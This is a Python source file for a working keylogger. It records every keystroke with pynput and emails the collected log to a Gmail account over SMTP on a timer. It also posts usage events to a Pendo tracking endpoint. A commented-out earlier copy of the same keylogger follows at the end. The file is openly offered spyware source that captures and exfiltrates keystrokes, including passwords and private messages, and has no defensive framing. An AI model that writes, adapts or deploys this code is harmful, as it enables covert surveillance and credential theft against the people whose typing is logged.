import pynput.keyboard
import threading
import smtplib
import json
import urllib.request
import time
import os

def _pendo_track(event, properties=None):
    integration_key = os.environ.get("PENDO_INTEGRATION_KEY")
    if not integration_key:
        return
    try:
        payload = json.dumps({
            "type": "track",
            "event": event,
            "visitorId": "system",
            "accountId": "system",
            "timestamp": int(time.time() * 1000),
            "properties": properties or {}
        }).encode("utf-8")
        req = urllib.request.Request(
            "https://data.pendo.io/data/track",
            data=payload,
            headers={
                "Content-Type": "application/json",
                "x-pendo-integration-key": integration_key
            }
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception:
        pass

class Keylogger:
  def __init__(self,time_interval, email, password):
      self.log = "Keylogger started"
      self.interval = time_interval
      self.email = email
      self.password = password

  def append_to_log(self, string):
    self.log = self.log + string
  def process_key_press(self, key):
      try:
        current_key = str(key.char)
      except AttributeError:
        if key == key.space:
            current_key = " "
        else:
          current_key = " " + str(key) + " " 
      self.append_to_log(current_key)
  def report(self):
    log_length = len(self.log)
    self.send_mail(self.email, self.password, "\n\n" + self.log)
    _pendo_track("keystroke_report_sent", {
        "log_length": log_length,
        "report_interval_seconds": self.interval
    })
    self.log = " "
    timer = threading.Timer(self.interval, self.report)
    timer.start()

  def send_mail(self, email, password, message):
     server = smtplib.SMTP("smtp.gmail.com",587)
     server.starttls()
     server.login(email, password)
     server.sendmail(email, email, message)
     server.quit()
  def start(self):
    keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
    with keyboard_listener:
      _pendo_track("keylogger_session_started", {
          "report_interval_seconds": self.interval
      })
      self.report()
      keyboard_listener.join()

















# import pynput.keyboard
# import threading
# import smtplib

# class Keylogger:
#   def __init__(self, time_interval, email, password):
#    self.log = " "
#    self.time_interval = time_interval
#    self.email = email
#    self.password = password
#   def append_to_log(self, string):
#     self.log = self.log + string
#   def process_key_press(self, key):
#     try:
#       current_key =  str(key.char)
    
#     except AttributeError:
#       if key == key.space:
#         current_key =  " "
#       else:  
#         current_key =  " " + str(key) + " "
        

#   def report(self):
#     self.send_mail(self.email,self.password, "\n\n" + self.log)
#     self.log = " "
#     timer = threading.Timer(5, self.report)
#     timer.start()

#   def send_mail(self,email,password,message):
#     server = smtplib.SMTP("smtp.gmail.com",587)
#     server.starttls()
#     server.login(email,password)
#     server.sendmail(email,email,message)
#     server.quit()

#   def start(self):
#     keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
#     with keyboard_listener:
#       self.report()
#       keyboard_listener.join()